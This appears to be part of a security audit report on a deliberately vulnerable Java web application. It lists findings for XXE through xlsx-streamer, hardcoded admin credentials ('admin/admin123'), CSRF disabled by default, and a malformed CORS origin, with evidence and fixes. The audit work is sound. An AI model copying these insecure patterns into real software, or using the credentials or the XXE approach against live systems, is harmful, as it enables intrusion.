### [HIGH] XXE via malicious xlsx file parsed by xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint accepts an attacker-supplied xlsx file and parses it with com.monitorjbl.xlsx StreamingReader. Versions below 2.1.0 of xlsx-streamer do not disable external entity resolution when unzipping/parsing the embedded XML (e.g. `xl/workbook.xml`). An attacker uploads a crafted xlsx containing an XML entity declaration (file:// read, http:// SSRF) and the parser resolves it, allowing local file disclosure or internal network requests. Fix: upgrade xlsx-streamer to ≥ 2.1.0 or disable external entities.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: User credentials, including an ADMIN account, are hardcoded in source as plaintext. Anyone with access to the source code or the compiled artifact (jar/class strings) can extract `admin/admin123` and log in with full ADMIN privileges. Passwords should be stored encoded (e.g., `PasswordEncoder`/BCrypt) and externalized to a secret store.

### [MEDIUM] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53-55`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The CSRF request matcher returns `false` (no CSRF validation) unless the property `joychou.security.csrf.enabled` is explicitly set to `true` in configuration. If the property is missing or misconfigured in any environment, all state-changing POST requests are unprotected, allowing cross-site request forgery attacks against authenticated users (e.g., via the remember-me cookie, which keeps sessions alive long-term).

### [LOW] Invalid CORS allowed origin entry
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```java
allowOrigins.add("joychou.org");
```
- **Explanation**: CORS origins must be fully qualified with a scheme (e.g., `https://joychou.org`). The entry `joychou.org` is not a valid origin, so the intended origin is silently not allowed — a security misconfiguration that can lead developers to "fix" it by loosening the whitelist (e.g., `*` with credentials), which would enable credentialed cross-origin attacks.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
